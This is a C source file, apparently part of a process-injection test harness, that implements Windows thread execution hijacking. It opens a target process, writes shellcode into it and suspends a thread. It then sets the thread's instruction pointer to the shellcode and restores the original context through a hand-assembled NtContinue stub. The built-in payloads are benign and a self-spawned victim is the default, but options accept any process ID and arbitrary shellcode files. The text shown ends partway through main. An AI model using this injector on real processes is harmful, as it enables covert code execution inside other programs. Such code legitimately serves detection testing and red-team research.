/*
 * Technique 4: Thread execution hijacking
 *
 *   OpenProcess -> VirtualAllocEx -> WriteProcessMemory
 *     -> (VirtualProtectEx RW -> RX)
 *   OpenThread(THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME)
 *     -> SuspendThread -> GetThreadContext
 *     -> set RIP to staged shellcode / RSP to a crafted remote stack
 *     -> SetThreadContext -> ResumeThread
 *
 *   The crafted stack has a return address pointing at a small remote restore
 *   stub.  When returning shellcode executes `ret`, the stub writes a completion
 *   marker and calls ntdll!NtContinue with a copy of the original thread
 *   CONTEXT, so the hijacked thread resumes exactly where it left off.
 *
 * Test harness options:
 *   --pid <pid>           inject into an existing process instead of spawning a victim
 *   --payload <name>      embedded payload: print_message (default), create_temp_file, exit_error
 *   --shellcode <file>    inject raw shellcode from a file instead of an embedded payload
 *   --victim-wait <ms>    lifetime of the self-spawned victim process (default 20000)
 *   --timeout <ms>        wait for shellcode completion / verification (default 5000)
 *   --thread-id <tid>     hijack the specified target thread
 *   --victim-mode <mode>  victim mode for --victim or spawned victim: threads|sleep
 *   --rwx                 allocate PAGE_EXECUTE_READWRITE (default: RW -> RX)
 *   --keep-victim         leave a spawned victim running after the test
 *   --victim              internal mode: run victim for --victim-wait and exit
 */

#define _WIN32_WINNT 0x0601

#include <windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>
#include <stdint.h>

#include "embedded_shellcodes.h"

#define DEFAULT_VICTIM_WAIT_MS 20000
#define DEFAULT_TIMEOUT_MS      5000
#define REMOTE_STACK_SIZE       0x4000
#define RESTORE_SETTLE_MS       200
#define COMPLETION_MARKER       0x4A484B31UL
#define RESTORED_MARKER         0x4A484B32UL
#define LANDING_STUB_OFFSET     0x200

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

#ifndef THREAD_ENTRY_SUSPENDED
#define THREAD_ENTRY_SUSPENDED 0x00000001
#endif

#ifndef THREAD_QUERY_LIMITED_INFORMATION
#define THREAD_QUERY_LIMITED_INFORMATION 0x0800
#endif

#define THREAD_IS_TERMINATED_CLASS 20
#define THREAD_SUSPEND_COUNT_CLASS 35

typedef NTSTATUS (NTAPI *pNtQueryInformationThread)(
    HANDLE ThreadHandle,
    ULONG ThreadInformationClass,
    PVOID ThreadInformation,
    ULONG ThreadInformationLength,
    PULONG ReturnLength);

typedef HRESULT (WINAPI *pSetThreadDescription)(HANDLE hThread, PCWSTR lpThreadDescription);
typedef HRESULT (WINAPI *pGetThreadDescription)(HANDLE hThread, PWSTR *ppszThreadDescription);

typedef enum {
    VICTIM_MODE_THREADS = 0,
    VICTIM_MODE_SLEEP = 1
} VictimMode;

typedef struct {
    const char    *name;
    const BYTE    *data;
    DWORD          size;
} Payload;

typedef struct {
    HANDLE handle;
    DWORD  tid;
    WCHAR  desc[64];
} ThreadInfo;

typedef struct {
    ThreadInfo *items;
    int         count;
    int         cap;
} ThreadSet;

static const Payload EMBEDDED_PAYLOADS[] = {
    { "print_message",    embed_print_message,    embed_print_message_len    },
    { "create_temp_file", embed_create_temp_file, embed_create_temp_file_len },
    { "exit_error",       embed_exit_error,       embed_exit_error_len       },
};

static const char *g_prog = "app.exe";
static pNtQueryInformationThread g_pNtQueryInformationThread = NULL;
static pSetThreadDescription g_pSetThreadDescription = NULL;
static pGetThreadDescription g_pGetThreadDescription = NULL;

static void usage(void)
{
    fprintf(stderr,
        "usage: %s [--pid PID] [--payload print_message|create_temp_file|exit_error]\n"
        "       %*s [--shellcode FILE] [--victim-wait MS] [--timeout MS]\n"
        "       %*s [--thread-id TID] [--victim-mode threads|sleep] [--rwx] [--keep-victim]\n"
        "\n"
        "preconditions:\n"
        "  target needs an accessible, non-suspended, non-terminated thread that can\n"
        "  be suspended safely and redirected without deadlocking the process;\n"
        "  requires THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME.\n"
        "lab victim (test harness only, not a generic real target):\n"
        "  --victim-mode threads creates extra idle worker thread(s) named\n"
        "    procinj-hijack-worker to suspend/hijack (default);\n"
        "  --victim-mode sleep just sleeps the main thread.\n"
        "real target selection:\n"
        "  --pid PID [--thread-id TID]; without --thread-id the injector skips\n"
        "  terminated/suspended threads and picks the first usable candidate, but\n"
        "  safety of an arbitrary thread cannot be proven remotely. Use --thread-id\n"
        "  for a known idle/waiting thread; verifiable payloads fail on --timeout\n"
        "  if the hijack target cannot execute the payload.\n"
        "cleanup:\n"
        "  the shellcode returns to a remote restore stub that calls NtContinue\n"
        "  with the saved original CONTEXT, so the hijacked thread resumes where it\n"
        "  left off. Remote buffers are freed after a completion marker is observed.\n",
        g_prog, (int)strlen(g_prog), "",
        (int)strlen(g_prog), "");
}

static void wide_to_narrow(const WCHAR *w, char *out, size_t out_size)
{
    if (!w || !out || out_size == 0) {
        return;
    }
    if (WideCharToMultiByte(CP_ACP, 0, w, -1, out, (int)out_size, NULL, NULL) == 0) {
        out[0] = '\0';
    }
    out[out_size - 1] = '\0';
}

static void load_dynamic_apis(void)
{
    HMODULE h_ntdll = GetModuleHandleW(L"ntdll.dll");
    HMODULE h_k32   = GetModuleHandleW(L"kernel32.dll");

    if (h_ntdll) {
        g_pNtQueryInformationThread =
            (pNtQueryInformationThread)(void *)GetProcAddress(h_ntdll, "NtQueryInformationThread");
    }
    if (h_k32) {
        g_pSetThreadDescription =
            (pSetThreadDescription)(void *)GetProcAddress(h_k32, "SetThreadDescription");
        g_pGetThreadDescription =
            (pGetThreadDescription)(void *)GetProcAddress(h_k32, "GetThreadDescription");
    }
}

/* Duplicate a standard handle so it can be inherited by the victim process.
 * This lets injected shellcode that writes to STD_OUTPUT_HANDLE appear in our
 * own captured stdout. */
static HANDLE duplicate_inheritable(HANDLE h)
{
    HANDLE dup = NULL;
    if (h == NULL || h == INVALID_HANDLE_VALUE) {
        return NULL;
    }
    if (!DuplicateHandle(GetCurrentProcess(), h, GetCurrentProcess(),
                         &dup, 0, TRUE, DUPLICATE_SAME_ACCESS)) {
        return NULL;
    }
    return dup;
}

static const WCHAR *victim_mode_name(VictimMode mode)
{
    return mode == VICTIM_MODE_SLEEP ? L"sleep" : L"threads";
}

static BOOL spawn_victim(DWORD wait_ms, VictimMode victim_mode, PROCESS_INFORMATION *pi)
{
    WCHAR exe[MAX_PATH];
    WCHAR cmdline[MAX_PATH + 192];
    STARTUPINFOW si;
    HANDLE h_in  = NULL;
    HANDLE h_out = NULL;
    HANDLE h_err = NULL;
    BOOL use_std = FALSE;
    BOOL ok;

    if (GetModuleFileNameW(NULL, exe, MAX_PATH) == 0) {
        fprintf(stderr, "[-] GetModuleFileNameW failed (error %lu)\n", GetLastError());
        return FALSE;
    }

    swprintf(cmdline, sizeof(cmdline) / sizeof(cmdline[0]),
             L"\"%ls\" --victim --victim-wait %lu --victim-mode %ls",
             exe, (unsigned long)wait_ms, victim_mode_name(victim_mode));

    h_in  = duplicate_inheritable(GetStdHandle(STD_INPUT_HANDLE));
    h_out = duplicate_inheritable(GetStdHandle(STD_OUTPUT_HANDLE));
    h_err = duplicate_inheritable(GetStdHandle(STD_ERROR_HANDLE));
    if (h_in != NULL && h_out != NULL && h_err != NULL) {
        use_std = TRUE;
    }

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    if (use_std) {
        si.dwFlags    = STARTF_USESTDHANDLES;
        si.hStdInput  = h_in;
        si.hStdOutput = h_out;
        si.hStdError  = h_err;
    }

    ZeroMemory(pi, sizeof(*pi));
    ok = CreateProcessW(exe, cmdline, NULL, NULL, TRUE, 0, NULL, NULL, &si, pi);
    if (!ok) {
        fprintf(stderr, "[-] CreateProcessW failed (error %lu)\n", GetLastError());
    }

    if (h_in)  CloseHandle(h_in);
    if (h_out) CloseHandle(h_out);
    if (h_err) CloseHandle(h_err);

    return ok;
}

static DWORD WINAPI victim_worker_proc(LPVOID param)
{
    (void)param;
    /* Idle loop: always suspendable, never exits on its own, and resumes
     * normally after the hijacked context is restored. */
    for (;;) {
        Sleep(50);
    }
    return 0;
}

static int run_victim(DWORD wait_ms, VictimMode mode)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)wait_ms;
    HANDLE h_worker = NULL;

    if (mode == VICTIM_MODE_THREADS) {
        DWORD worker_tid = 0;
        h_worker = CreateThread(NULL, 0, victim_worker_proc, NULL, 0, &worker_tid);
        if (h_worker && g_pSetThreadDescription) {
            g_pSetThreadDescription(h_worker, L"procinj-hijack-worker");
        }
    }

    /* Keep the main thread alive in slices so the process lifetime matches
     * --victim-wait without preventing process exit. */
    for (;;) {
        ULONGLONG now = GetTickCount64();
        ULONGLONG left;
        DWORD slice;
        if (now >= deadline) {
            break;
        }
        left = deadline - now;
        slice = left > 50 ? 50 : (DWORD)left;
        Sleep(slice);
    }

    if (h_worker) {
        CloseHandle(h_worker);
    }
    return 0;
}

static BYTE *read_file(const char *path, DWORD *size_out)
{
    FILE *f;
    long len;
    BYTE *buf;

    f = fopen(path, "rb");
    if (!f) {
        fprintf(stderr, "[-] cannot open shellcode file '%s'\n", path);
        return NULL;
    }
    if (fseek(f, 0, SEEK_END) != 0) {
        fclose(f);
        fprintf(stderr, "[-] fseek failed on '%s'\n", path);
        return NULL;
    }
    len = ftell(f);
    if (len <= 0) {
        fclose(f);
        fprintf(stderr, "[-] shellcode file '%s' is empty or unreadable\n", path);
        return NULL;
    }
    rewind(f);
    buf = (BYTE *)malloc((size_t)len);
    if (!buf) {
        fclose(f);
        fprintf(stderr, "[-] out of memory reading '%s'\n", path);
        return NULL;
    }
    if (fread(buf, 1, (size_t)len, f) != (size_t)len) {
        fclose(f);
        free(buf);
        fprintf(stderr, "[-] short read on '%s'\n", path);
        return NULL;
    }
    fclose(f);
    *size_out = (DWORD)len;
    return buf;
}

static void free_thread_set(ThreadSet *ts)
{
    int i;
    for (i = 0; i < ts->count; i++) {
        if (ts->items[i].handle) {
            CloseHandle(ts->items[i].handle);
        }
    }
    free(ts->items);
    ZeroMemory(ts, sizeof(*ts));
}

static BOOL query_thread_ulong(HANDLE h_thread, ULONG info_class, ULONG *value_out)
{
    ULONG value = 0;
    NTSTATUS status;

    if (!g_pNtQueryInformationThread) {
        return FALSE;
    }
    status = g_pNtQueryInformationThread(h_thread, info_class,
                                         &value, sizeof(value), NULL);
    if (!NT_SUCCESS(status)) {
        return FALSE;
    }
    *value_out = value;
    return TRUE;
}

static BOOL add_thread(ThreadSet *ts, DWORD tid, int report_errors)
{
    HANDLE h;
    ThreadInfo *new_items;
    ULONG terminated = 0;
    ULONG suspend_count = 0;
    WCHAR desc[64];

    /* Hijacking needs context get/set and suspend/resume. Ask for query
     * rights too so we can validate thread state and read descriptions, but
     * fall back to the minimal right set if needed. */
    h = OpenThread(THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME |
                   THREAD_QUERY_INFORMATION | THREAD_QUERY_LIMITED_INFORMATION,
                   FALSE, tid);
    if (!h) {
        h = OpenThread(THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME,
                       FALSE, tid);
    }
    if (!h) {
        if (report_errors) {
            fprintf(stderr, "[-] OpenThread(%lu) failed (error %lu; needs "
                            "THREAD_GET_CONTEXT|THREAD_SET_CONTEXT|THREAD_SUSPEND_RESUME)\n",
                    (unsigned long)tid, GetLastError());
        }
        return FALSE;
    }

    if (query_thread_ulong(h, THREAD_IS_TERMINATED_CLASS, &terminated) &&
        terminated != 0) {
        if (report_errors) {
            fprintf(stderr, "[-] thread %lu is terminated\n", (unsigned long)tid);
        }
        CloseHandle(h);
        return FALSE;
    }
    if (query_thread_ulong(h, THREAD_SUSPEND_COUNT_CLASS, &suspend_count) &&
        suspend_count != 0) {
        if (report_errors) {
            fprintf(stderr, "[-] thread %lu is already suspended (suspend count %lu)\n",
                    (unsigned long)tid, (unsigned long)suspend_count);
        }
        CloseHandle(h);
        return FALSE;
    }

    ZeroMemory(desc, sizeof(desc));
    if (g_pGetThreadDescription) {
        PWSTR pdesc = NULL;
        if (SUCCEEDED(g_pGetThreadDescription(h, &pdesc)) && pdesc) {
            wcsncpy(desc, pdesc, sizeof(desc) / sizeof(desc[0]) - 1);
            desc[sizeof(desc) / sizeof(desc[0]) - 1] = L'\0';
            LocalFree(pdesc);
        }
    }

    if (ts->count == ts->cap) {
        int new_cap = ts->cap == 0 ? 8 : ts->cap * 2;
        new_items = (ThreadInfo *)realloc(ts->items,
                                          (size_t)new_cap * sizeof(ThreadInfo));
        if (!new_items) {
            CloseHandle(h);
            return FALSE;
        }
        ts->items = new_items;
        ts->cap = new_cap;
    }

    ZeroMemory(&ts->items[ts->count], sizeof(ts->items[ts->count]));
    ts->items[ts->count].handle = h;
    ts->items[ts->count].tid = tid;
    memcpy(ts->items[ts->count].desc, desc, sizeof(desc));
    ts->count++;
    return TRUE;
}

static int collect_process_threads(DWORD pid, ThreadSet *ts)
{
    HANDLE snap;
    THREADENTRY32 te;
    BOOL more;

    snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (snap == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[-] CreateToolhelp32Snapshot failed (error %lu)\n", GetLastError());
        return 0;
    }

    ZeroMemory(&te, sizeof(te));
    te.dwSize = sizeof(te);
    more = Thread32First(snap, &te);
    while (more) {
        if (te.th32OwnerProcessID == pid && !(te.dwFlags & THREAD_ENTRY_SUSPENDED)) {
            add_thread(ts, te.th32ThreadID, 0);
        }
        more = Thread32Next(snap, &te);
    }
    CloseHandle(snap);
    return ts->count;
}

static void print_thread_info(const ThreadInfo *ti)
{
    char desc_ascii[128];
    wide_to_narrow(ti->desc, desc_ascii, sizeof(desc_ascii));
    if (desc_ascii[0] != '\0') {
        printf("tid=%lu desc=\"%s\"", (unsigned long)ti->tid, desc_ascii);
    } else {
        printf("tid=%lu", (unsigned long)ti->tid);
    }
}

static BOOL resolve_remote_ntdll_export(DWORD pid, const char *export_name,
                                        ULONGLONG *remote_addr_out)
{
    HANDLE snap;
    MODULEENTRY32W me;
    BOOL more;
    ULONGLONG remote_base = 0;
    HMODULE local_base;
    FARPROC local_proc;
    ULONG_PTR offset;

    local_base = GetModuleHandleW(L"ntdll.dll");
    if (!local_base) {
        fprintf(stderr, "[-] local ntdll.dll not found\n");
        return FALSE;
    }
    local_proc = GetProcAddress(local_base, export_name);
    if (!local_proc) {
        fprintf(stderr, "[-] local ntdll!%s not found\n", export_name);
        return FALSE;
    }
    offset = (ULONG_PTR)local_proc - (ULONG_PTR)local_base;

    snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[-] module snapshot for pid %lu failed (error %lu)\n",
                (unsigned long)pid, GetLastError());
        return FALSE;
    }

    ZeroMemory(&me, sizeof(me));
    me.dwSize = sizeof(me);
    more = Module32FirstW(snap, &me);
    while (more) {
        if (_wcsicmp(me.szModule, L"ntdll.dll") == 0) {
            remote_base = (ULONGLONG)(ULONG_PTR)me.modBaseAddr;
            break;
        }
        more = Module32NextW(snap, &me);
    }
    CloseHandle(snap);

    if (remote_base == 0) {
        fprintf(stderr, "[-] ntdll.dll not found in target pid %lu module list\n",
                (unsigned long)pid);
        return FALSE;
    }

    *remote_addr_out = remote_base + (ULONGLONG)offset;
    printf("[+] remote ntdll!%s: target ntdll=0x%p local=0x%p offset=0x%lx -> 0x%p\n",
           export_name, (void *)(ULONG_PTR)remote_base, (void *)local_base,
           (unsigned long)offset, (void *)(ULONG_PTR)*remote_addr_out);
    return TRUE;
}

static void emit_bytes(BYTE *buf, size_t *off, const BYTE *bytes, size_t n)
{
    memcpy(buf + *off, bytes, n);
    *off += n;
}

static void emit_u32le(BYTE *buf, size_t *off, DWORD v)
{
    buf[(*off)++] = (BYTE)(v & 0xFF);
    buf[(*off)++] = (BYTE)((v >> 8) & 0xFF);
    buf[(*off)++] = (BYTE)((v >> 16) & 0xFF);
    buf[(*off)++] = (BYTE)((v >> 24) & 0xFF);
}

static void emit_u64le(BYTE *buf, size_t *off, ULONGLONG v)
{
    int i;
    for (i = 0; i < 8; i++) {
        buf[(*off)++] = (BYTE)((v >> (i * 8)) & 0xFF);
    }
}

/* Build the x64 restore stub.  It is entered via `ret` from the shellcode, so
 * at entry RSP is 16-byte aligned (shellcode entry RSP % 16 == 8 plus the 8
 * byte return address pop).  The stub:
 *   sub rsp, 0x20                    ; shadow space, keep 16-byte alignment
 *   mov rax, marker_addr
 *   mov dword ptr [rax], MARKER
 *   mov rcx, context_addr            ; CONTEXT* arg for NtContinue
 *   xor edx, edx                     ; TestAlert = FALSE
 *   mov rax, NtContinue_addr
 *   call rax
 *   ud2                              ; unreachable if NtContinue succeeds
 */
static size_t build_restore_stub(BYTE *stub, ULONG_PTR marker_addr,
                                 ULONG_PTR ctx_addr, ULONGLONG ntcontinue_addr)
{
    static const BYTE sub_rsp_20[] = { 0x48, 0x83, 0xEC, 0x20 };
    static const BYTE mov_rax[]    = { 0x48, 0xB8 };
    static const BYTE mov_dword_rax[] = { 0xC7, 0x00 };
    static const BYTE mov_rcx[]    = { 0x48, 0xB9 };
    static const BYTE xor_edx[]    = { 0x31, 0xD2 };
    static const BYTE call_rax[]   = { 0xFF, 0xD0 };
    static const BYTE ud2[]        = { 0x0F, 0x0B };
    size_t off = 0;

    emit_bytes(stub, &off, sub_rsp_20, sizeof(sub_rsp_20));
    emit_bytes(stub, &off, mov_rax, sizeof(mov_rax));
    emit_u64le(stub, &off, (ULONGLONG)marker_addr);
    emit_bytes(stub, &off, mov_dword_rax, sizeof(mov_dword_rax));
    emit_u32le(stub, &off, COMPLETION_MARKER);
    emit_bytes(stub, &off, mov_rcx, sizeof(mov_rcx));
    emit_u64le(stub, &off, (ULONGLONG)ctx_addr);
    emit_bytes(stub, &off, xor_edx, sizeof(xor_edx));
    emit_bytes(stub, &off, mov_rax, sizeof(mov_rax));
    emit_u64le(stub, &off, ntcontinue_addr);
    emit_bytes(stub, &off, call_rax, sizeof(call_rax));
    emit_bytes(stub, &off, ud2, sizeof(ud2));
    return off;
}

/* Landing stub entered via NtContinue with all original registers/flags
 * restored. It records RESTORED_MARKER without touching registers or flags,
 * then jumps to the original RIP. The injector waits for this marker before
 * freeing the restore-stub context/stack/shellcode allocations. */
static size_t build_landing_stub(BYTE *stub, ULONG_PTR landing_addr,
                                 ULONG_PTR restored_marker_addr,
                                 ULONGLONG orig_rip)
{
    size_t off = 0;
    int i;
    int32_t disp;

    /* mov dword ptr [rip+disp32], RESTORED_MARKER */
    stub[off++] = 0xC7;
    stub[off++] = 0x05;
    disp = (int32_t)((ULONGLONG)restored_marker_addr - ((ULONGLONG)landing_addr + off + 8));
    emit_u32le(stub, &off, (DWORD)disp);
    emit_u32le(stub, &off, RESTORED_MARKER);

    /* jmp qword ptr [rip+0]; dq orig_rip */
    stub[off++] = 0xFF;
    stub[off++] = 0x25;
    emit_u32le(stub, &off, 0);
    for (i = 0; i < 8; i++) {
        stub[off++] = (BYTE)((orig_rip >> (i * 8)) & 0xFF);
    }
    return off;
}

static BOOL build_temp_file_path(WCHAR *path, size_t cch, DWORD pid)
{
    WCHAR temp_dir[MAX_PATH + 1];
    DWORD n = GetTempPathW(MAX_PATH, temp_dir);
    if (n == 0 || n >= MAX_PATH) {
        return FALSE;
    }
    swprintf(path, cch, L"%ls%lu.txt", temp_dir, (unsigned long)pid);
    return TRUE;
}

static BOOL wait_for_marker(HANDLE h_proc, LPVOID remote_marker,
                            DWORD marker_value, DWORD timeout_ms,
                            int *process_exited_out)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)timeout_ms;

    for (;;) {
        DWORD marker = 0;
        SIZE_T rd = 0;
        if (ReadProcessMemory(h_proc, remote_marker, &marker, sizeof(marker), &rd) &&
            rd == sizeof(marker) && marker == marker_value) {
            return TRUE;
        }
        if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
            *process_exited_out = 1;
            return FALSE;
        }
        if (GetTickCount64() >= deadline) {
            return FALSE;
        }
        Sleep(20);
    }
}

int main(int argc, char **argv)
{
    DWORD target_pid    = 0;
    DWORD target_tid    = 0;
    DWORD victim_wait   = DEFAULT_VICTIM_WAIT_MS;
    DWORD timeout_ms    = DEFAULT_TIMEOUT_MS;
    const char *payload_name = "print_message";
    const char *shellcode_path = NULL;
    int use_rwx = 0;
    int keep_victim = 0;
    int victim_mode_arg = 0;
    VictimMode victim_mode = VICTIM_MODE_THREADS;

    const BYTE *sc = NULL;
    DWORD sc_size = 0;
    const char *sc_source = NULL;
    int sc_owned = 0;
    const char *result_check = NULL;

    PROCESS_INFORMATION pi;
    BOOL spawned = FALSE;

    HANDLE h_proc = NULL;
    LPVOID remote_sc = NULL;
    LPVOID remote_ctx = NULL;
    LPVOID remote_marker = NULL;
    LPVOID remote_marker2 = NULL;
    LPVOID remote_stack = NULL;
    LPVOID remote_stub = NULL;
    SIZE_T written = 0;
    DWORD old_protect = 0;

    ThreadSet threads;
    ThreadInfo *target = NULL;
    HANDLE h_thread = NULL;
    DWORD target_thread_id = 0;
    ULONGLONG remote_ntcontinue = 0;

    CONTEXT orig_ctx;
    CONTEXT hijack_ctx;
    int orig_valid = 0;
    int suspended = 0;
    int context_hijacked = 0;
    int resumed = 0;
    int safe_to_free = 0;
    int free_payload = 0;
    int process_exited = 0;
    DWORD process_code = 0;

    DWORD prev_suspend;
    DWORD prev_resume;
    DWORD wait_res;
    int rc = 1;
    int i;

    ZeroMemory(&pi, sizeof(pi));
    ZeroMemory(&threads, sizeof(threads));
    ZeroMemory(&orig_ctx, sizeof(orig_ctx));
    ZeroMemory(&hijack_ctx, sizeof(hijack_ctx));

    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--victim") == 0) {
            victim_mode_arg = 1;
        } else if (strcmp(argv[i], "--victim-wait") == 0 && i + 1 < argc) {
            victim_wait = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--victim-mode") == 0 && i + 1 < argc) {
            const char *m = argv[++i];
            if (strcmp(m, "threads") == 0) {
                victim_mode = VICTIM_MODE_THREADS;
            } else if (strcmp(m, "sleep") == 0) {
                victim_mode = VICTIM_MODE_SLEEP;
            } else {
                fprintf(stderr, "[-] unknown victim mode '%s' (try threads, sleep)\n", m);
                return 2;
            }
        } else if (strcmp(argv[i], "--pid") == 0 && i + 1 < argc) {
            target_pid = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--thread-id") == 0 && i + 1 < argc) {
            target_tid = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--payload") == 0 && i + 1 < argc) {
            payload_name = argv[++i];
        } else if (strcmp(argv[i], "--shellcode") == 0 && i + 1 < argc) {
            shellcode_path = argv[++i];
        } else if (strcmp(argv[i], "--timeout") == 0 && i + 1 < argc) {
            timeout_ms = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--rwx") == 0) {
            use_rwx = 1;
        } else if (strcmp(argv[i], "--keep-victim") == 0) {
            keep_victim = 1;
        } else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            usage();
            return 0;
        } else {
            fprintf(stderr, "[-] unknown or incomplete option: %s\n", argv[i]);
            usage();
            return 2;
        }
    }

    load_dynamic_apis();

    if (victim_mode_arg) {
        return run_victim(victim_wait, victim_mode);
    }

    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[*] Technique 4: thread execution hijacking "
           "(SuspendThread/GetThreadContext/SetThreadContext/ResumeThread)\n");
    printf("[*] required precondition: target has an accessible, non-suspended, "
           "non-terminated thread that can be safely suspended/redirected; "
           "Save original context for restoration\n");

    /* Resolve the payload. */
    if (shellcode_path != NULL) {
        BYTE *file_buf = read_file(shellcode_path, &sc_size);
        if (!file_buf) {
            return 1;
        }
        sc = file_buf;
        sc_owned = 1;
        sc_source = shellcode_path;
        result_check = NULL;
    } else {
        for (i = 0; i < (int)(sizeof(EMBEDDED_PAYLOADS) / sizeof(EMBEDDED_PAYLOADS[0])); i++) {
            if (strcmp(payload_name, EMBEDDED_PAYLOADS[i].name) == 0) {
                sc = EMBEDDED_PAYLOADS[i].data;
                sc_size = EMBEDDED_PAYLOADS[i].size;
                sc_source = EMBEDDED_PAYLOADS[i].name;
                result_check = EMBEDDED_PAYLOADS[i].name;
                break;
            }
        }
        if (!sc) {
            fprintf(stderr, "[-] unknown embedded payload '%s' (try print_message, create_temp_file, exit_error)\n",
                    payload_name);
            return 2;
        }
    }
    printf("[+] payload: %s (%lu bytes)\n", sc_source, (unsigned long)sc_size);

    /* Obtain a target PID. By default spawn our own benign victim process. */
    if (target_pid == 0) {
        if (!spawn_victim(victim_wait, victim_mode, &pi)) {
            goto cleanup;
        }
        spawned = TRUE;
        target_pid = pi.dwProcessId;
        printf("[+] spawned victim pid=%lu tid=%lu mode=%ls\n",
               (unsigned long)target_pid, (unsigned long)pi.dwThreadId,
               victim_mode_name(victim_mode));
        if (victim_mode == VICTIM_MODE_THREADS) {
            printf("[*] lab victim precondition: --victim-mode threads creates an extra idle "
                   "worker thread named procinj-hijack-worker (test harness only, not a generic real target)\n");
        } else {
            printf("[*] lab victim precondition: --victim-mode sleep sleeps the main thread "
                   "(test harness only, not a generic real target)\n");
        }
        Sleep(150); /* let the victim finish loader/thread initialization */
    }
    printf("[+] target pid: %lu%s\n", (unsigned long)target_pid,
           spawned ? " (spawned victim)" : " (existing process)");
    if (!spawned) {
        printf("[*] real target: --pid %lu; a suitable suspendable thread must already exist "
               "(select with --thread-id TID)\n", (unsigned long)target_pid);
        printf("[*] required access: PROCESS_VM_OPERATION|PROCESS_VM_WRITE|PROCESS_VM_READ and "
               "THREAD_GET_CONTEXT|THREAD_SET_CONTEXT|THREAD_SUSPEND_RESUME\n");
    }

    /* Remove any stale side-effect marker so verification cannot false-pass. */
    if (result_check && strcmp(result_check, "create_temp_file") == 0) {
        WCHAR stale[MAX_PATH + 64];
        if (build_temp_file_path(stale, sizeof(stale) / sizeof(stale[0]), target_pid)) {
            if (DeleteFileW(stale)) {
                printf("[*] removed pre-existing temp marker %ls\n", stale);
            }
        } else {
            fprintf(stderr, "[-] GetTempPathW failed; cannot verify create_temp_file\n");
            goto cleanup;
        }
    }

    /* 1. OpenProcess (note: PROCESS_CREATE_THREAD is not requested). */
    h_proc = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
                         PROCESS_VM_READ | PROCESS_QUERY_INFORMATION | SYNCHRONIZE,
                         FALSE, target_pid);
    if (!h_proc) {
        fprintf(stderr, "[-] OpenProcess(%lu) failed (error %lu)\n",
                (unsigned long)target_pid, GetLastError());
        goto cleanup;
    }
    printf("[+] OpenProcess: success (no PROCESS_CREATE_THREAD)\n");

    /* Resolve remote ntdll!NtContinue for the restore stub. */
    if (!resolve_remote_ntdll_export(target_pid, "NtContinue", &remote_ntcontinue)) {
        goto cleanup;
    }

    /* 2. Select target thread and validate suspendability. */
    if (target_tid != 0) {
        if (!add_thread(&threads, target_tid, 1)) {
            fprintf(stderr, "[-] target thread selection failed: tid=%lu is missing, terminated, "
                    "suspended, or not accessible\n", (unsigned long)target_tid);
            goto cleanup;
        }
        target = &threads.items[0];
        printf("[+] target thread: ");
        print_thread_info(target);
        printf(" (explicit --thread-id, validated non-terminated/non-suspended)\n");
    } else if (spawned && victim_mode == VICTIM_MODE_THREADS) {
        collect_process_threads(target_pid, &threads);
        for (i = 0; i < threads.count; i++) {
            if (threads.items[i].desc[0] != L'\0' &&
                wcsstr(threads.items[i].desc, L"procinj-hijack-worker") != NULL) {
                target = &threads.items[i];
                break;
            }
        }
        if (!target) {
            for (i = 0; i < threads.count; i++) {
                if (threads.items[i].tid != pi.dwThreadId) {
                    target = &threads.items[i];
                    break;
                }
            }
        }
        if (!target) {
            fprintf(stderr, "[-] precondition not met: spawned victim has no extra worker thread "
                    "to hijack\n");
            goto cleanup;
        }
        printf("[+] target thread: ");
        print_thread_info(target);
        printf(" (spawned victim worker thread)\n");
    } else if (spawned) {
        collect_process_threads(target_pid, &threads);
        for (i = 0; i < threads.count; i++) {
            if (threads.items[i].tid == pi.dwThreadId) {
                target = &threads.items[i];
                break;
            }
        }
        if (!target && threads.count > 0) {
            target = &threads.items[0];
        }
        if (!target) {
            fprintf(stderr, "[-] precondition not met: no usable thread found in spawned victim\n");
            goto cleanup;
        }
        printf("[+] target thread: ");
        print_thread_info(target);
        printf(" (spawned victim main thread)\n");
    } else {
        if (collect_process_threads(target_pid, &threads) == 0) {
            fprintf(stderr, "[-] precondition not met: no usable non-suspended, non-terminated "
                    "threads found in pid %lu\n", (unsigned long)target_pid);
            goto cleanup;
        }
        printf("[*] thread candidates in pid %lu:\n", (unsigned long)target_pid);
        for (i = 0; i < threads.count; i++) {
            printf("      ");
            print_thread_info(&threads.items[i]);
            printf("\n");
        }
        target = &threads.items[0];
        printf("[+] target thread: ");
        print_thread_info(target);
        printf(" (first usable candidate)\n");
        printf("[*] remote thread safety cannot be proven; use --thread-id TID to choose a known "
               "idle/waiting thread\n");
    }
    h_thread = target->handle;
    target_thread_id = target->tid;

    /* 3. Stage shellcode and supporting remote buffers. */
    remote_sc = VirtualAllocEx(h_proc, NULL, sc_size,
                               MEM_COMMIT | MEM_RESERVE,
                               use_rwx ? PAGE_EXECUTE_READWRITE : PAGE_READWRITE);
    if (!remote_sc) {
        fprintf(stderr, "[-] VirtualAllocEx(shellcode) failed (error %lu)\n", GetLastError());
        goto cleanup;
    }
